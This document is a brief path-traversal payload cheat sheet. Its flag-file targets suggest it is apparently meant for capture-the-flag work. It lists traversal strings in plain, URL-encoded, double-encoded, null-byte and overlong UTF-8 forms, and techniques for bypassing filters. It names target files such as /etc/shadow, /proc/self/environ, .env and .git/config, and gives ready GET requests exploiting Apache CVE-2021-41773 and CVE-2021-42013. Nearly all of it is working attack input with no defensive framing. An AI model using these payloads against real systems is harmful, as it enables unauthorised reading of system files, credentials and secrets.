# Path Traversal Reference

## Key Payloads

### Basic Traversal
```
../../../etc/passwd
..\..\..\..\windows\system32\drivers\etc\hosts
....//....//....//etc/passwd
```

### URL Encoding
```
..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
..%252f..%252f..%252fetc/passwd  (double encoding)
```

### Null Byte (PHP < 5.3.4)
```
../../../etc/passwd%00
../../../etc/passwd%00.jpg
```

### Unicode/UTF-8
```
..%c0%af..%c0%af..%c0%afetc/passwd
..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc/passwd
```

### Common Targets
```
# Linux
/etc/passwd
/etc/shadow
/etc/hosts
/proc/self/environ
/proc/self/cmdline
/flag.txt
/flag
/app/flag.txt

# Windows
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\inetpub\wwwroot\web.config

# Application
../../.env
../../config.py
../../app.py
../../package.json
../../.git/config
```

### Bypass Techniques
- If ../ is stripped: ....// or ...\/ or ....\/
- If path must start with expected dir: /var/www/images/../../../etc/passwd
- If extension is appended: use null byte %00 or long path to truncate
- If absolute path required: /etc/passwd directly

### Apache CVE-2021-41773 / CVE-2021-42013
```
GET /cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
GET /cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd
```
